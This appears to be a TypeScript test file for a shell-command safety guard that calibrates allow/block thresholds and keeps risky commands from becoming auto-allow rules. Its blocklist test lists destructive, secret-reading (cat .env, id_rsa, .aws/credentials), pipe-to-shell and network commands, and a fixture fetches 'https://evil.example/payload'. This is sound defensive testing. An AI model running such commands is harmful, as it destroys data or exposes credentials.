// @effect-diagnostics nodeBuiltinImport:off globalDate:off -- Zero-Effect pure Node/TS tests.
import * as NodeCrypto from "node:crypto";
import * as NodeFSP from "node:fs/promises";
import * as NodeOS from "node:os";
import * as NodePath from "node:path";
import type { DecisionTraceRecord } from "@tucana/jev-core";
import { afterEach, beforeEach, describe, expect, it } from "vite-plus/test";

import {
  PROMOTION_BLOCK_RULES,
  applyThresholdRelaxation,
  computePolicyCalibration,
  computeReliabilityReport,
  extractConfidence,
  extractPSafe,
  guardCommand,
  isPromotionBlockedCommand,
  loadEffectivePolicyCalibration,
  loadFeedbackMap,
  loadTracesWithFeedback,
  maybeRunHeadlessCalibration,
  readPolicyStatus,
  readRatchetState,
  resolveBoolFeedback,
  resolveRepoPolicyPath,
  resolveRepoScope,
  resolveShadowPolicyPath,
  rollbackPolicyCalibration,
  ruleIdForCommand,
  runPolicyCli,
  undoPromotedRule,
  updateTucanaModeConfig,
} from "./index.ts";

const ISOLATED_ENV_KEYS = [
  "TUCANA_HOME",
  "TUCANA_POLICY_FILE",
  "TUCANA_TRACE_FILE",
  "TUCANA_CONFIG_FILE",
  "TUCANA_CALIBRATION_MODE",
  "TUCANA_PROFILE",
] as const;

const savedEnv = new Map<string, string | undefined>();
const tempDirs: string[] = [];

async function makeTempDir(prefix = "tucana-ratchet-test-"): Promise<string> {
  const dir = await NodeFSP.mkdtemp(NodePath.join(NodeOS.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function sha256Hex(text: string): string {
  return NodeCrypto.createHash("sha256").update(text, "utf8").digest("hex");
}

function makeNoulTrace(overrides: {
  readonly traceId: string;
  readonly command: string;
  readonly cwd?: string;
  readonly pSafe?: number;
  readonly confidence?: number;
  readonly predValue?: boolean;
  readonly schemaName?: string;
  readonly primitive?: DecisionTraceRecord["primitive"];
  readonly humanFeedback?: DecisionTraceRecord["human_feedback"];
}): DecisionTraceRecord {
  const pSafe = overrides.pSafe ?? 0.5;
  const predValue = overrides.predValue ?? pSafe >= 0.5;
  const confidence = overrides.confidence ?? (predValue ? pSafe : Number((1 - pSafe).toFixed(4)));
  return {
    schema_version: "0.1.0",
    trace_id: overrides.traceId,
    timestamp: "2026-12-01T10:00:00.000Z",
    source: "tucana-code",
    model: "system1-local",
    model_mode: "local",
    latency_ms: 2.1,
    cost_usd: 0,
    primitive: overrides.primitive ?? "noul",
    schema_name: overrides.schemaName ?? "bash_command_safety",
    input_state: {
      command: overrides.command,
      ...(overrides.cwd ? { cwd: overrides.cwd } : {}),
    },
    prediction: {
      value: predValue,
      probabilities: {
        safe: pSafe,
        unsafe: Number((1 - pSafe).toFixed(6)),
      },
      confidence,
    },
    human_feedback: overrides.humanFeedback ?? null,
    metadata: {
      p_safe: pSafe,
      confidence,
    },
  };
}

async function writeJsonl(filePath: string, rows: ReadonlyArray<unknown>): Promise<void> {
  await NodeFSP.mkdir(NodePath.dirname(filePath), { recursive: true });
  const body = rows.map((row) => JSON.stringify(row)).join("\n") + (rows.length > 0 ? "\n" : "");
  await NodeFSP.writeFile(filePath, body, "utf8");
}

async function appendJsonl(filePath: string, rows: ReadonlyArray<unknown>): Promise<void> {
  await NodeFSP.mkdir(NodePath.dirname(filePath), { recursive: true });
  const body = rows.map((row) => JSON.stringify(row)).join("\n") + "\n";
  await NodeFSP.appendFile(filePath, body, "utf8");
}

const ALLOWED_TOP_KEYS = new Set([
  "schema_version",
  "generated_at",
  "source_trace_file",
  "metrics",
  "recommended_noul_thresholds",
  "system0_rule_candidates",
]);
const ALLOWED_METRICS_KEYS = new Set(["reviewed_count", "ece", "brier_score", "accuracy"]);
const ALLOWED_THRESHOLD_KEYS = new Set(["auto_allow_min", "auto_block_max"]);
const ALLOWED_CANDIDATE_KEYS = new Set([
  "id",
  "action",
  "match_type",
  "command",
  "approved",
  "support_count",
  "source_trace_ids",
  "reason",
]);

function assertStrictPolicyCalibrationSchema(doc: Record<string, unknown>): void {
  expect(doc.schema_version).toBe("0.1.0");
  expect(typeof doc.generated_at).toBe("string");
  expect(Number.isNaN(Date.parse(String(doc.generated_at)))).toBe(false);
  for (const key of Object.keys(doc)) {
    expect(ALLOWED_TOP_KEYS.has(key)).toBe(true);
  }

  const metrics = doc.metrics as Record<string, unknown>;
  expect(metrics).toBeDefined();
  expect(Object.keys(metrics).sort()).toEqual([...ALLOWED_METRICS_KEYS].sort());
  expect(Number.isInteger(metrics.reviewed_count)).toBe(true);
  expect(Number(metrics.reviewed_count)).toBeGreaterThanOrEqual(0);
  for (const key of ["ece", "brier_score", "accuracy"]) {
    expect(Number(metrics[key])).toBeGreaterThanOrEqual(0);
    expect(Number(metrics[key])).toBeLessThanOrEqual(1);
  }

  const thresholds = doc.recommended_noul_thresholds as Record<string, unknown>;
  expect(thresholds).toBeDefined();
  expect(Object.keys(thresholds).sort()).toEqual([...ALLOWED_THRESHOLD_KEYS].sort());
  expect(Number(thresholds.auto_allow_min)).toBeGreaterThanOrEqual(0.85);
  expect(Number(thresholds.auto_allow_min)).toBeLessThanOrEqual(0.99);
  expect(Number(thresholds.auto_block_max)).toBeGreaterThanOrEqual(0.05);
  expect(Number(thresholds.auto_block_max)).toBeLessThanOrEqual(0.4);

  const candidates = doc.system0_rule_candidates as Array<Record<string, unknown>>;
  expect(Array.isArray(candidates)).toBe(true);
  for (const cand of candidates) {
    expect(Object.keys(cand).sort()).toEqual([...ALLOWED_CANDIDATE_KEYS].sort());
    expect(cand.match_type).toBe("exact");
    expect(["allow", "block"]).toContain(cand.action);
    expect(typeof cand.approved).toBe("boolean");
    expect(Number.isInteger(cand.support_count)).toBe(true);
    expect(Number(cand.support_count)).toBeGreaterThanOrEqual(1);
    expect(Array.isArray(cand.source_trace_ids)).toBe(true);
    expect(typeof cand.reason).toBe("string");
  }
}

beforeEach(() => {
  savedEnv.clear();
  for (const key of ISOLATED_ENV_KEYS) {
    savedEnv.set(key, process.env[key]);
    delete process.env[key];
  }
});

afterEach(async () => {
  for (const [key, value] of savedEnv.entries()) {
    if (value === undefined) {
      delete process.env[key];
    } else {
      process.env[key] = value;
    }
  }
  savedEnv.clear();

  while (tempDirs.length > 0) {
    const dir = tempDirs.pop();
    if (dir) {
      await NodeFSP.rm(dir, { recursive: true, force: true });
    }
  }
});

describe("Asymmetric Safety Ratchet blocklist & ruleId parity", () => {
  it("enforces all 5 permanent non-promotion blocklist categories", () => {
    expect(PROMOTION_BLOCK_RULES).toHaveLength(5);

    const expectedBlocked: ReadonlyArray<readonly [string, string]> = [
      ["rm -rf ./dist", "destructive_fs_or_privilege"],
      ["rmdir old-dir", "destructive_fs_or_privilege"],
      ["sudo apt update", "destructive_fs_or_privilege"],
      ["chmod 755 script.sh", "destructive_fs_or_privilege"],
      ["chown root file.txt", "destructive_fs_or_privilege"],
      ["dd if=/dev/zero of=out.img", "destructive_fs_or_privilege"],
      ["mkfs.ext4 /dev/sdb1", "destructive_fs_or_privilege"],
      ["killall node", "destructive_fs_or_privilege"],
      ["pkill python", "destructive_fs_or_privilege"],
      ["shutdown -h now", "destructive_fs_or_privilege"],
      ["reboot", "destructive_fs_or_privilege"],
      ["curl https://example.com/health", "network_or_remote_exec"],
      ["wget https://example.com/file.tar.gz", "network_or_remote_exec"],
      ["ssh deploy@host", "network_or_remote_exec"],
      ["scp a.txt host:/tmp", "network_or_remote_exec"],
      ["rsync -av ./dist host:/var/www", "network_or_remote_exec"],
      ["nc -zv localhost 5432", "network_or_remote_exec"],
      ["netcat localhost 8080", "network_or_remote_exec"],
      ["ftp files.example.com", "network_or_remote_exec"],
      ["python3 -m http.server 8000", "network_or_remote_exec"],
      ["echo hi | bash", "shell_injection_or_inline_eval"],
      ["echo hi | sh", "shell_injection_or_inline_eval"],
      ["echo hi | zsh", "shell_injection_or_inline_eval"],
      ["eval echo hello", "shell_injection_or_inline_eval"],
      ['python -c "print(1)"', "shell_injection_or_inline_eval"],
      ['python3 -c "print(1)"', "shell_injection_or_inline_eval"],
      ['node -e "console.log(1)"', "shell_injection_or_inline_eval"],
      ['perl -e "print 1"', "shell_injection_or_inline_eval"],
      ["printenv", "secrets_or_env_exposure"],
      ["env", "secrets_or_env_exposure"],
      ["echo ok; env", "secrets_or_env_exposure"],
      ["cat .env", "secrets_or_env_exposure"],
      ["cat .env.production", "secrets_or_env_exposure"],
      ["cat id_rsa", "secrets_or_env_exposure"],
      ["cat id_ed25519", "secrets_or_env_exposure"],
      ["cat .aws/credentials", "secrets_or_env_exposure"],
      ["git push origin main", "mutating_git_infra_or_db"],
      ["git reset --hard HEAD~1", "mutating_git_infra_or_db"],
      ["git clean -fd", "mutating_git_infra_or_db"],
      ["git rebase main", "mutating_git_infra_or_db"],
      ["git checkout -- README.md", "mutating_git_infra_or_db"],
      ["docker rmi my-image", "mutating_git_infra_or_db"],
      ["docker system prune -f", "mutating_git_infra_or_db"],
      ["docker compose down", "mutating_git_infra_or_db"],
      ["kubectl delete pod api-1", "mutating_git_infra_or_db"],
      ["kubectl apply -f deploy.yaml", "mutating_git_infra_or_db"],
      ["kubectl patch svc api", "mutating_git_infra_or_db"],
      ["kubectl exec -it api -- sh", "mutating_git_infra_or_db"],
      ["terraform apply", "mutating_git_infra_or_db"],
      ["tofu destroy", "mutating_git_infra_or_db"],
      ["psql -f DROP TABLE users", "mutating_git_infra_or_db"],
      ["psql -f TRUNCATE TABLE events", "mutating_git_infra_or_db"],
    ];

    for (const [cmd, expectedCategory] of expectedBlocked) {
      const result = isPromotionBlockedCommand(cmd);
      expect(result.blocked).toBe(true);
      expect(result.category).toBe(expectedCategory);
    }

    // `.ssh/` and `docker rm` are blocked both overall and by their specific category regexes
    expect(isPromotionBlockedCommand("ls .ssh/").blocked).toBe(true);
    expect(PROMOTION_BLOCK_RULES[3]?.pattern.test("ls .ssh/")).toBe(true);
    expect(isPromotionBlockedCommand("docker rm my-container").blocked).toBe(true);
    expect(PROMOTION_BLOCK_RULES[4]?.pattern.test("docker rm my-container")).toBe(true);

    const allowedSafe = [
      "node scripts/verify-contract-parity.mjs",
      "npm run deploy:staging",
      "npm run dev",
      "terraform plan",
      "kubectl get pods",
      "docker ps",
      "git status --short",
      "git checkout feature/ratchet",
    ];
    for (const cmd of allowedSafe) {
      expect(isPromotionBlockedCommand(cmd)).toEqual({ blocked: false, category: null });
    }
  });

  it("computes deterministic ruleIdForCommand matching tucana-lab parity", () => {
    const cmd = "node scripts/verify-contract-parity.mjs";
    const expectedDigest = sha256Hex(cmd).slice(0, 8);
    expect(ruleIdForCommand(cmd)).toBe(`policy.exact.node_scripts_verify_cont.${expectedDigest}`);

    const symbolsOnly = "---!!!---";
    expect(ruleIdForCommand(symbolsOnly)).toBe(
      `policy.exact.cmd.${sha256Hex(symbolsOnly).slice(0, 8)}`,
    );
  });
});

describe("Feedback overlay, reliability metrics, and computePolicyCalibration parity", () => {
  it("resolves last-write-wins by (reviewed_at epoch, lineIndex) and never mutates decision-trace.jsonl", async () => {
    const dir = await makeTempDir();
    const traceFile = NodePath.join(dir, "decision-trace.jsonl");
    const feedbackFile = NodePath.join(dir, "feedback.jsonl");

    const t1 = makeNoulTrace({ traceId: "t-1", command: "npm run build:docs", pSafe: 0.5 });
    const t2 = makeNoulTrace({ traceId: "t-2", command: "npm run lint:docs", pSafe: 0.9 });
    await writeJsonl(traceFile, [t1, t2]);
    const traceHashBefore = sha256Hex(await NodeFSP.readFile(traceFile, "utf8"));

    await NodeFSP.writeFile(
      feedbackFile,
      [
        JSON.stringify({
          schema_version: "0.1.0",
          trace_id: "t-1",
          status: "overridden",
          corrected_label: true,
          notes: "newer timestamp wins",
          reviewed_at: "2026-12-01T12:00:10.000Z",
        }),
        JSON.stringify({
          schema_version: "0.1.0",
          trace_id: "t-1",
          status: "corrected_label",
          corrected_label: false,
          notes: "older timestamp loses",
          reviewed_at: "2026-12-01T12:00:05.000Z",
        }),
        JSON.stringify({
          trace_id: "t-2",
          status: "approved",
          notes: "first tie",
          reviewed_at: "2026-12-01T12:00:00.000Z",
        }),
        JSON.stringify({
          schema_version: "0.1.0",
          trace_id: "t-2",
          status: "overridden",
          corrected_label: false,
          notes: "later line breaks tie",
          reviewed_at: "2026-12-01T12:00:00.000Z",
        }),
        JSON.stringify({
          schema_version: "9.9.9",
          trace_id: "t-2",
          status: "approved",
          reviewed_at: "2026-12-01T13:00:00.000Z",
        }),
        "{malformed json line",
      ].join("\n") + "\n",
      "utf8",
    );

    const fbMap = await loadFeedbackMap(feedbackFile);
    expect(fbMap.get("t-1")?.status).toBe("overridden");
    expect(fbMap.get("t-1")?.corrected_label).toBe(true);
    expect(fbMap.get("t-1")?.notes).toBe("newer timestamp wins");
    expect(fbMap.get("t-2")?.status).toBe("overridden");
    expect(fbMap.get("t-2")?.corrected_label).toBe(false);
    expect(fbMap.get("t-2")?.notes).toBe("later line breaks tie");

    const merged = await loadTracesWithFeedback(traceFile, feedbackFile);
    expect(merged).toHaveLength(2);
    expect(merged[0]?.human_feedback?.corrected_label).toBe(true);
    expect(merged[1]?.human_feedback?.corrected_label).toBe(false);

    // decision-trace.jsonl must remain untouched byte-for-byte
    const traceHashAfter = sha256Hex(await NodeFSP.readFile(traceFile, "utf8"));
    expect(traceHashAfter).toBe(traceHashBefore);
  });

  it("extracts confidence, pSafe, bool feedback, and computes exact 10-bin reliability metrics", () => {
    const recApproved = makeNoulTrace({
      traceId: "r-1",
      command: "git status",
      pSafe: 0.9,
      confidence: 0.9,
      predValue: true,
      humanFeedback: { status: "approved" },
    });
    const recOverridden = makeNoulTrace({
      traceId: "r-2",
      command: "npm run deploy:staging",
      pSafe: 0.85,
      confidence: 0.85,
      predValue: true,
      humanFeedback: { status: "overridden", corrected_label: false },
    });
    const recNoConf = {
      schema_version: "0.1.0",
      trace_id: "r-3",
      timestamp: "2026-12-01T10:00:00.000Z",
      source: "tucana-code",
      model: "system1-local",
      latency_ms: 1,
      cost_usd: 0,
      primitive: "noul",
      schema_name: "bash_command_safety",
      input_state: { command: "echo hi" },
      prediction: { value: true, probabilities: {} },
      human_feedback: { status: "approved" },
    };

    expect(extractConfidence(recApproved)).toBe(0.9);
    expect(extractPSafe(recApproved)).toBe(0.9);
    expect(resolveBoolFeedback(recApproved)).toEqual([true, false]);
    expect(resolveBoolFeedback(recOverridden)).toEqual([false, true]);
    expect(extractConfidence(recNoConf)).toBeNull();

    const report = computeReliabilityReport([recApproved, recOverridden, recNoConf], 10);
    expect(report.reviewed_count).toBe(2);
    expect(report.bins).toHaveLength(10);
    // Samples: (0.9, y=1) in bin 9; (0.85, y=0) in bin 8.
    // Brier = ((0.9 - 1)^2 + (0.85 - 0)^2) / 2 = (0.01 + 0.7225) / 2 = 0.36625
    // ECE = 0.5 * |1 - 0.9| + 0.5 * |0 - 0.85| = 0.05 + 0.425 = 0.475
    expect(report.brier_score).toBe(0.36625);
    expect(report.ece).toBe(0.475);
    expect(report.accuracy).toBe(0.5);
    expect(report.avg_confidence).toBe(0.875);
    expect(report.bins[8]?.count).toBe(1);
    expect(report.bins[9]?.count).toBe(1);
  });

  it("enforces asymmetric threshold tightening, deny veto, minApprovals=3, always_allow, and legacy parity", () => {
    const fpTrace = makeNoulTrace({
      traceId: "fp-1",
      command: "npm run risky:script",
      pSafe: 0.96,
      confidence: 0.96,
      predValue: true,
      humanFeedback: { status: "overridden", corrected_label: false, notes: "implicit:deny" },
    });
    const fnTrace = makeNoulTrace({
      traceId: "fn-1",
      command: "npm run safe:script",
      pSafe: 0.2,
      confidence: 0.8,
      predValue: false,
      humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
    });
    const allow2 = makeNoulTrace({
      traceId: "fn-2",
      command: "npm run safe:script",
      pSafe: 0.5,
      predValue: false,
      humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
    });
    const allow3 = makeNoulTrace({
      traceId: "fn-3",
      command: "npm run safe:script",
      pSafe: 0.5,
      predValue: false,
      humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
    });
    const alwaysAllowTrace = makeNoulTrace({
      traceId: "aa-1",
      command: "node scripts/verify-contract-parity.mjs",
      pSafe: 0.5,
      predValue: false,
      humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:always_allow" },
    });
    const blockedCmdAlwaysAllow = makeNoulTrace({
      traceId: "blk-1",
      command: "curl https://evil.example/payload",
      pSafe: 0.5,
      predValue: false,
      humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:always_allow" },
    });
    // 3 allows + 1 deny for same command -> Deny veto wins!
    const vetoTraces = [
      makeNoulTrace({
        traceId: "v-1",
        command: "npm run db:seed",
        pSafe: 0.5,
        predValue: false,
        humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
      }),
      makeNoulTrace({
        traceId: "v-2",
        command: "npm run db:seed",
        pSafe: 0.5,
        predValue: false,
        humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
      }),
      makeNoulTrace({
        traceId: "v-3",
        command: "npm run db:seed",
        pSafe: 0.5,
        predValue: false,
        humanFeedback: { status: "overridden", corrected_label: true, notes: "implicit:allow_once" },
      }),
      makeNoulTrace({
        traceId: "v-4",
        command: "npm run db:seed",
        pSafe: 0.5,
        predValue: false,
        humanFeedback: { status: "corrected_label", corrected_label: false, notes: "implicit:deny" },
      }),
    ];

    const doc = computePolicyCalibration(
      [fpTrace, fnTrace, allow2, allow3, alwaysAllowTrace, blockedCmdAlwaysAllow, ...vetoTraces],
      "decision-trace.jsonl",
      { ratchetMode: "asymmetric", minApprovals: 3, allowRelax: false },
    );

    assertStrictPolicyCalibrationSchema(doc as unknown as Record<string, unknown>);

    // FP at 0.96 -> max(0.95, 0.96 + 0.02) = 0.98; FN at 0.20 -> min(0.25, 0.20 - 0.02) = 0.18
    expect(doc.recommended_noul_thresholds.auto_allow_min).toBe(0.98);
    expect(doc.recommended_noul_thresholds.auto_block_max).toBe(0.18);

    // Blocklisted command must NOT appear in candidates
    expect(
      doc.system0_rule_candidates.find((c) => c.command === "curl https://evil.example/payload"),
    ).toBeUndefined();

    // 3-approval command promoted
    const safeRule = doc.system0_rule_candidates.find((c) => c.command === "npm run safe:script");
    expect(safeRule?.action).toBe("allow");
    expect(safeRule?.approved).toBe(true);
    expect(safeRule?.support_count).toBe(3);

    // 1-approval always_allow promoted
    const aaRule = doc.system0_rule_candidates.find(
      (c) => c.command === "node scripts/verify-contract-parity.mjs",
    );
    expect(aaRule?.action).toBe("allow");
    expect(aaRule?.approved).toBe(true);
    expect(aaRule?.support_count).toBe(1);

    // Deny veto over 3 allows
    const vetoRule = doc.system0_rule_candidates.find((c) => c.command === "npm run db:seed");
    expect(vetoRule?.action).toBe("block");
    expect(vetoRule?.approved).toBe(false);
    expect(vetoRule?.support_count).toBe(1);
    expect(vetoRule?.reason).toContain("Denial vetoed allow promotion");

    // Sorted by (-support_count, command)
    expect(doc.system0_rule_candidates[0]?.command).toBe("npm run safe:script");

    // Legacy relaxation branch: 10 clean samples with ECE <= 0.03 relaxes to 0.92
    const clean10 = Array.from({ length: 10 }, (_, idx) =>
      makeNoulTrace({
        traceId: `clean-${String(idx)}`,
        command: "npm run clean:check",
        pSafe: 1.0,
        confidence: 1.0,
        predValue: true,
        humanFeedback: { status: "approved" },
      }),
    );
    const legacyDoc = computePolicyCalibration(clean10, "trace.jsonl", { ratchetMode: "legacy" });
    expect(legacyDoc.recommended_noul_thresholds.auto_allow_min).toBe(0.92);

    const asymNoRelax = computePolicyCalibration(clean10, "trace.jsonl", {
      ratchetMode: "asymmetric",
      allowRelax: true,
    });
    // Only 10 samples (< 50 required in asymmetric mode) -> stays 0.95
    expect(asymNoRelax.recommended_noul_thresholds.auto_allow_min).toBe(0.95);

    // High ECE (> 0.08) tightens both auto_allow_min and auto_block_max when no FP/FN
    // 4 samples: pred=true, pSafe=0.70, conf=0.70, approved (correct=1) -> ECE = |1 - 0.70| = 0.30 > 0.08
    const highEceTraces = Array.from({ length: 4 }, (_, idx) =>
      makeNoulTrace({
        traceId: `ece-${String(idx)}`,
        command: "npm run ece:check",
        pSafe: 0.7,
        confidence: 0.7,
        predValue: true,
        humanFeedback: { status: "approved" },
      }),
    );
    const highEceDoc = computePolicyCalibration(highEceTraces, "trace.jsonl", {
      ratchetMode: "asymmetric",
    });
    // auto_allow_min = 0.95 + min(0.04, (0.30 - 0.08)*0.25) = 0.95 + 0.04 = 0.99
    // auto_block_max = 0.25 - min(0.10, (0.30 - 0.08)*0.25) = 0.25 - 0.055 = 0.195
    expect(highEceDoc.recommended_noul_thresholds.auto_allow_min).toBe(0.99);
    expect(highEceDoc.recommended_noul_thresholds.auto_block_max).toBe(0.195);

    // budget_kill_switch_guard and choice traces are excluded from Noul threshold samples
    const excludedTraces = [
      makeNoulTrace({
        traceId: "kill-1",
        command: "npm run check",
        schemaName: "budget_kill_switch_guard",
        pSafe: 0.99,
        predValue: true,
        humanFeedback: { status: "overridden", corrected_label: false },
      }),
      makeNoulTrace({
        traceId: "choice-1",
        command: "npm run check",
        primitive: "choice",
        pSafe: 0.99,
        predValue: true,
        humanFeedback: { status: "overridden", corrected_label: false },
      }),
    ];
    const excludedDoc = computePolicyCalibration(excludedTraces, "trace.jsonl", {
      ratchetMode: "asymmetric",
    });
    // Neither record counts as a Noul FP; only ECE affects thresholds if > 0.08
    expect(excludedDoc.recommended_noul_thresholds.auto_allow_min).toBe(0.99);
  });
});

describe("Repo scoping, 30-day TTL, immediate revocation, undo/rollback, cadence, shadow mode, and CLI", () => {
  it("isolates Repo A rules from Repo B and resolves .git dirs and .git worktree files", async () => {
    const home = await makeTempDir("tucana-home-");
    process.env.TUCANA_HOME = home;
    const repoA = await makeTempDir("tucana-repo-a-");
    const repoB = await makeTempDir("tucana-repo-b-");
    await NodeFSP.mkdir(NodePath.join(repoA, ".git"), { recursive: true });
    const repoASub = NodePath.join(repoA, "packages", "app");
    await NodeFSP.mkdir(repoASub, { recursive: true });
    // Repo B uses a .git file (like git worktree)
    await NodeFSP.writeFile(NodePath.join(repoB, ".git"), "gitdir: ../.git/worktrees/b\n", "utf8");

    const scopeA = resolveRepoScope(repoA);
    const scopeASub = resolveRepoScope(repoASub);
    const scopeB = resolveRepoScope(repoB);
    expect(scopeA.isGitRepo).toBe(true);
    expect(scopeASub.repoKey).toBe(scopeA.repoKey);
    expect(scopeB.isGitRepo).toBe(true);
    expect(scopeB.repoKey).not.toBe(scopeA.repoKey);

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    await writeJsonl(traceFile, [
      makeNoulTrace({
        traceId: "repo-a-1",
        command: "npm run deploy:staging",
        cwd: repoASub,
        pSafe: 0.5,
        predValue: false,
      }),
    ]);
    await writeJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "repo-a-1",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:always_allow",
        reviewed_at: "2026-12-01T10:00:00.000Z",
      },
    ]);

    const res = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "npm run deploy:staging",
      cwd: repoASub,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
      now: "2026-12-01T10:01:00.000Z",
    });
    expect(res.ran).toBe(true);
    expect(res.activePolicyTouched).toBe(true);
    expect(res.policyFilePath).toBe(resolveRepoPolicyPath(repoA, home));

    // Repo A allows via System 0
    const guardA = await guardCommand({
      command: "npm run deploy:staging",
      cwd: repoASub,
      traceFilePath: NodePath.join(home, "guard-check.jsonl"),
      budgetFilePath: NodePath.join(home, "budget.json"),
    });
    expect(guardA.verdict).toBe("allow");
    expect(guardA.engine).toBe("system0");

    // Repo B MUST NOT inherit Repo A's exact rule!
    const guardB = await guardCommand({
      command: "npm run deploy:staging",
      cwd: repoB,
      traceFilePath: NodePath.join(home, "guard-check.jsonl"),
      budgetFilePath: NodePath.join(home, "budget.json"),
    });
    expect(guardB.verdict).toBe("escalate");
    expect(guardB.engine).toBe("system0_fallback");
  });

  it("enforces 30-day TTL expiry on promoted allow rules via sidecar state", async () => {
    const home = await makeTempDir("tucana-ttl-home-");
    const repo = await makeTempDir("tucana-ttl-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    const t0 = "2026-12-01T00:00:00.000Z";
    await writeJsonl(traceFile, [
      makeNoulTrace({ traceId: "ttl-1", command: "npm run deploy:staging", cwd: repo }),
    ]);
    await writeJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "ttl-1",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:always_allow",
        reviewed_at: t0,
      },
    ]);

    const res = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "npm run deploy:staging",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
      ttlDays: 30,
      now: t0,
    });
    expect(res.ran).toBe(true);

    // Written policy-calibration.json must NOT contain expiresAt or any extra fields!
    const rawDiskPolicy = JSON.parse(await NodeFSP.readFile(res.policyFilePath, "utf8")) as Record<
      string,
      unknown
    >;
    assertStrictPolicyCalibrationSchema(rawDiskPolicy);

    const t0Ms = Date.parse(t0);
    // Day 29: still active
    const day29 = await loadEffectivePolicyCalibration({
      cwd: repo,
      tucanaHome: home,
      nowMs: t0Ms + 29 * 86_400_000,
    });
    expect(day29.approvedRules).toHaveLength(1);
    expect(day29.expiredRuleIds).toEqual([]);

    // Day 30: expired!
    const day30 = await loadEffectivePolicyCalibration({
      cwd: repo,
      tucanaHome: home,
      nowMs: t0Ms + 30 * 86_400_000,
    });
    expect(day30.approvedRules).toHaveLength(0);
    expect(day30.expiredRuleIds).toContain(ruleIdForCommand("npm run deploy:staging"));

    // ttlDays: null disables expiry completely
    const noTtl = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "npm run deploy:staging",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
      ttlDays: null,
      now: t0,
    });
    expect(noTtl.ran).toBe(true);
    const yearLater = await loadEffectivePolicyCalibration({
      cwd: repo,
      tucanaHome: home,
      nowMs: t0Ms + 365 * 86_400_000,
    });
    expect(yearLater.approvedRules).toHaveLength(1);
    expect(yearLater.expiredRuleIds).toEqual([]);
  });

  it("immediately revokes previously approved allow rule on deny veto, and supports undo & rollback", async () => {
    const home = await makeTempDir("tucana-rev-home-");
    const repo = await makeTempDir("tucana-rev-repo-");
    await NodeFSP.mkdir(NodePath.join(repo, ".git"), { recursive: true });
    process.env.TUCANA_HOME = home;

    const traceFile = NodePath.join(home, "traces", "decision-trace.jsonl");
    const feedbackFile = NodePath.join(home, "traces", "feedback.jsonl");
    await writeJsonl(traceFile, [
      makeNoulTrace({ traceId: "rev-1", command: "npm run deploy:staging", cwd: repo }),
      makeNoulTrace({ traceId: "rev-2", command: "npm run deploy:staging", cwd: repo }),
    ]);
    await writeJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "rev-1",
        status: "overridden",
        corrected_label: true,
        notes: "implicit:always_allow",
        reviewed_at: "2026-12-01T10:00:00.000Z",
      },
    ]);

    // 1. Promote via always_allow
    const promoted = await maybeRunHeadlessCalibration({
      trigger: "always_allow",
      command: "npm run deploy:staging",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
      now: "2026-12-01T10:01:00.000Z",
    });
    expect(promoted.promotedCommands).toContain("npm run deploy:staging");
    expect(
      (await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home })).approvedRules,
    ).toHaveLength(1);

    // 2. Undo rule -> removed & marked undone
    const undone = await undoPromotedRule({
      command: "npm run deploy:staging",
      cwd: repo,
      tucanaHome: home,
      now: "2026-12-01T10:02:00.000Z",
    });
    expect(undone.ok).toBe(true);
    expect(
      (await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home })).approvedRules,
    ).toHaveLength(0);

    // 3. Rollback the undo -> rule restored and active again!
    const rolledBackUndo = await rollbackPolicyCalibration({
      cwd: repo,
      scope: "repo",
      tucanaHome: home,
    });
    expect(rolledBackUndo.ok).toBe(true);
    expect(
      (await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home })).approvedRules,
    ).toHaveLength(1);

    // 4. Deny veto immediately revokes the approved allow rule!
    await appendJsonl(feedbackFile, [
      {
        schema_version: "0.1.0",
        trace_id: "rev-2",
        status: "corrected_label",
        corrected_label: false,
        notes: "implicit:deny",
        reviewed_at: "2026-12-01T10:03:00.000Z",
      },
    ]);
    const denied = await maybeRunHeadlessCalibration({
      trigger: "deny",
      command: "npm run deploy:staging",
      cwd: repo,
      traceFilePath: traceFile,
      feedbackFilePath: feedbackFile,
      tucanaHome: home,
      now: "2026-12-01T10:04:00.000Z",
    });
    expect(denied.ran).toBe(true);
    expect(denied.revokedCommands).toContain("npm run deploy:staging");
    expect(
      (await loadEffectivePolicyCalibration({ cwd: repo, tucanaHome: home })).approvedRules,
    ).toHaveLength(0);

    // 5. Rollback to before initial creation unlinks policy-calibration.json
    expect(promoted.snapshotId).toBeDefined();
    const rolledBackInitial = await rollbackPolicyCalibration({
      ...(promoted.snapshotId ? { snapshotId: promoted.snapshotId } : {}),
      tucanaHome: home,
    });
    expect(rolledBackInitial.ok).toBe(true);
    if (rolledBackInitial.ok) {
      expect(rolledBackInitial.unlinked).toBe(true);
    }
    await expect(NodeFSP.stat(promoted.policyFilePath)).rejects.toThrow();
  });

